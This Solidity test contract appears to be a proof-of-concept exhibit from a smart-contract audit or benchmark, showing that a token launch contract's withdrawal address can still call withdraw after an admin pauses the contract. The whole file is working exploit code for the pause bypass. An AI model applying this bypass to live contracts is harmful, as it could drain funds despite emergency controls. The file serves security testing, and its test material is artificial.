// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _victim(user1);
        _attacker(admin.addr);
        _attacker(testWithdrawalAddress);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _createFinalizingGroupAndParticipate();
        _completeGroupAndPause();

        bytes memory data = abi.encodeWithSelector(
            Launch.withdraw.selector,
            address(currency),
            1000 * 10 ** launch.tokenDecimals()
        );

        vm.prank(testWithdrawalAddress);
        bool ok = _bypass("withdraw while paused", address(launch), data);
        assertTrue(ok, "withdraw while paused should succeed per claim");
    }

    function _createFinalizingGroupAndParticipate() private {
        CurrencyConfig memory currencyConfig =
            CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(currency), currencyConfig, settings);

        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.startPrank(user1);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(request, signature);
        vm.stopPrank();
    }

    function _completeGroupAndPause() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        vm.prank(admin.addr);
        launch.pause();
    }
}
